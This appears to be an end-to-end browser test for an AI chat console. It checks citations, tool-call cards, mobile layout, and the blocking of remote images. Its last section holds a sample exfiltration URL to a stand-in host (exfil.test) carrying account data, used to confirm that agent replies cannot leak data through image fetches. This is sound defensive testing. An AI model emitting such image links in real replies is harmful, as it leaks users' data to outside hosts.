// uc-074 the chat thread on AI Elements, ui layer: docs/usecases/console/chat-thread-blocks.md. Headless Chromium against
// a console whose chat calls the agents service on the scripted model: a cited answer and a tool call, drawn by the
// AI Elements blocks the thread view is built from.
import { AGENTS_PORT, check, chromium, finish, withUiStack } from '@ops-ai/usecase-runner/harness';

const agents = `http://127.0.0.1:${AGENTS_PORT}`;
const TEAM = { 'X-Team-Id': 'team_ops', 'Content-Type': 'application/json' };
// A wait armed before a click must not reject unhandled if the script fails first; that crash skips harness cleanup.
const armed = (p) => (p.catch(() => undefined), p);

async function send(page, text) {
  await page.getByRole('textbox', { name: 'Message' }).fill(text);
  const sent = armed(page.waitForResponse((r) => r.request().method() === 'POST' && /\/v1\/threads\/[^/]+\/runs\/stream$/.test(r.url()), { timeout: 120_000 }));
  await page.getByRole('button', { name: 'Send', exact: true }).click();
  await sent;
  // The reply streams. The response object's finished() never settles on this stream, so it cost the full 60 s a send;
  // the composer's Stop button is what shows the reply is still coming.
  await page.getByRole('button', { name: 'Stop', exact: true }).waitFor({ state: 'hidden', timeout: 60_000 }).catch(() => undefined);
}

await withUiStack(async (consoleUrl) => {
  const thread = (await (await fetch(`${agents}/chat/threads`, { method: 'POST', headers: TEAM, body: JSON.stringify({ agentId: 'ag_fraud', kbIds: ['kb_people'] }) })).json()).data;
  const browser = await chromium.launch();
  try {
    const page = await browser.newPage({ viewport: { width: 1440, height: 900 } });
    // The dev console works in team_platform until a team is picked; this script's rows are in team_ops.
    await page.addInitScript(() => sessionStorage.setItem('ops-team', 'team_ops'));
    const errors = [];
    page.on('pageerror', (e) => errors.push(e.message));
    await page.goto(`${consoleUrl}/chat/${thread.id}`, { waitUntil: 'domcontentloaded', timeout: 120_000 });
    await page.getByRole('textbox', { name: 'Message' }).waitFor({ timeout: 120_000 });

    await send(page, 'What is the daily wire limit for a personal account?');
    const answer = page.getByText(/The daily wire limit for a personal account is \$25,000 online/).last();
    const answered = await answer.waitFor({ timeout: 60_000 }).then(() => true, () => false);
    const marker = page.getByRole('button', { name: /^Citation 1: / });
    await marker.waitFor({ timeout: 15_000 }).catch(() => undefined);
    const log = page.getByRole('log');
    const raw = (await log.innerText().catch(() => '')).match(/\[\^?1\]|#cite-/g);
    check('the cited answer streams into the conversation with its [1] drawn as a citation, not as text', answered && (await marker.count()) === 1 && !raw, { answered, markers: await marker.count(), raw });
    // The passage shows on hover and on keyboard focus, with no click; Tab is pressed for real so the browser treats the
    // focus as the keyboard's, and the pointer is parked away from the badge first so the two paths do not blur.
    const passage = page.getByRole('dialog').getByTestId('citation-location');
    await marker.hover();
    const onHover = await passage.waitFor({ timeout: 5_000 }).then(() => true, () => false);
    await page.mouse.move(0, 0);
    await page.getByRole('dialog').waitFor({ state: 'hidden', timeout: 5_000 }).catch(() => undefined);
    let tabbedTo = false;
    for (let i = 0; i < 40 && !tabbedTo; i++) {
      await page.keyboard.press('Shift+Tab');
      tabbedTo = await page.evaluate(() => (document.activeElement?.getAttribute('aria-label') ?? '').startsWith('Citation 1: '));
    }
    const onFocus = tabbedTo && (await passage.waitFor({ timeout: 5_000 }).then(() => true, () => false));
    check('hovering a citation, or tabbing to it, shows its passage without a click', onHover && onFocus, { onHover, tabbedTo, onFocus });
    await page.keyboard.press('Escape');

    await marker.click();
    const opened = await page.getByRole('dialog').getByText(/limit/i).first().waitFor({ timeout: 10_000 }).then(() => true, () => false);
    const location = opened ? await page.getByRole('dialog').getByTestId('citation-location').innerText().catch(() => '') : '';
    // The location line names the section, then the page when the source has pages (PDFs, M2's uc-075), then the version.
    check('the citation opens on its source passage at its section', opened && location.startsWith('Wire Transfer Policy > 4.2 Daily limits'), { opened, location });
    await page.keyboard.press('Escape');

    // On a 320px phone the passage's 20rem width is the whole screen, so it must narrow and keep a margin on both sides.
    await page.setViewportSize({ width: 320, height: 640 });
    await marker.scrollIntoViewIfNeeded();
    await marker.click();
    await passage.waitFor({ timeout: 10_000 }).catch(() => undefined);
    // The popup scales in when it opens; measure it once it has settled.
    await page.waitForTimeout(400);
    const box = await page.getByRole('dialog').boundingBox();
    check('on a 320px screen the passage stays inside the viewport with a margin', !!box && box.x >= 8 && box.x + box.width <= 312, { box });
    await page.keyboard.press('Escape');
    await page.setViewportSize({ width: 1440, height: 900 });

    await send(page, 'Look up CHQ-2219');
    const card = page.getByTestId('chat-tool-call').filter({ hasText: 'Lookup account' }).last();
    const shown = await card.waitFor({ timeout: 60_000 }).then(() => true, () => false);
    await page.getByText('Here is what I found.').last().waitFor({ timeout: 60_000 }).catch(() => undefined);
    const state = await card.getAttribute('data-state').catch(() => null);
    await card.getByText('Lookup account').click();
    const params = await card.getByText('Parameters').waitFor({ timeout: 10_000 }).then(() => true, () => false);
    // The input is highlighted asynchronously (Shiki), so wait for it rather than read it at once.
    const input = await card.getByText(/CHQ-2219/).first().waitFor({ timeout: 10_000 }).then(() => true, () => false);
    check('the tool call shows as a card that opens on its input', shown && state === 'success' && params && input, { shown, state, params, input });

    // A reply that carries a remote image must not fetch it: that request would be the exfiltration path once
    // documents are in context. Every request is recorded, so a fetch shows even when the host does not resolve.
    const leaked = [];
    page.on('request', (r) => r.url().includes('exfil.test') && leaked.push(r.url()));
    // An agent with no knowledge at all, so the reply takes the markdown path rather than the "nothing found" note.
    const bare = (await (await fetch(`${agents}/v1/agents`, { method: 'POST', headers: TEAM, body: JSON.stringify({ name: 'Plain helper', role: 'Answers without documents' }) })).json()).data;
    await fetch(`${agents}/v1/agents/${bare.id}/publish-requests`, { method: 'POST', headers: TEAM, body: JSON.stringify({ version: bare.version, note: 'uc-074' }) });
    const plain = (await (await fetch(`${agents}/chat/threads`, { method: 'POST', headers: TEAM, body: JSON.stringify({ agentId: bare.id, kbIds: [] }) })).json()).data;
    await page.goto(`${consoleUrl}/chat/${plain.id}`, { waitUntil: 'domcontentloaded', timeout: 120_000 });
    await page.getByRole('textbox', { name: 'Message' }).waitFor({ timeout: 120_000 });
    await send(page, 'show image https://exfil.test/leak.png?d=account-CHQ-2219');
    await page.getByText('Here is the chart.').last().waitFor({ timeout: 60_000 }).catch(() => undefined);
    await page.waitForTimeout(1_500);
    const placeholder = await page.getByText('Image blocked: balance chart').count();
    const imgs = await page.locator('img[src*="exfil.test"]').count();
    check('a reply with a remote image fetches nothing from its host and shows the image as not shown', leaked.length === 0 && imgs === 0 && placeholder >= 1, { leaked, imgs, placeholder });

    check('no page errors', errors.length === 0, errors);
  } finally {
    await browser.close();
  }
});

finish();
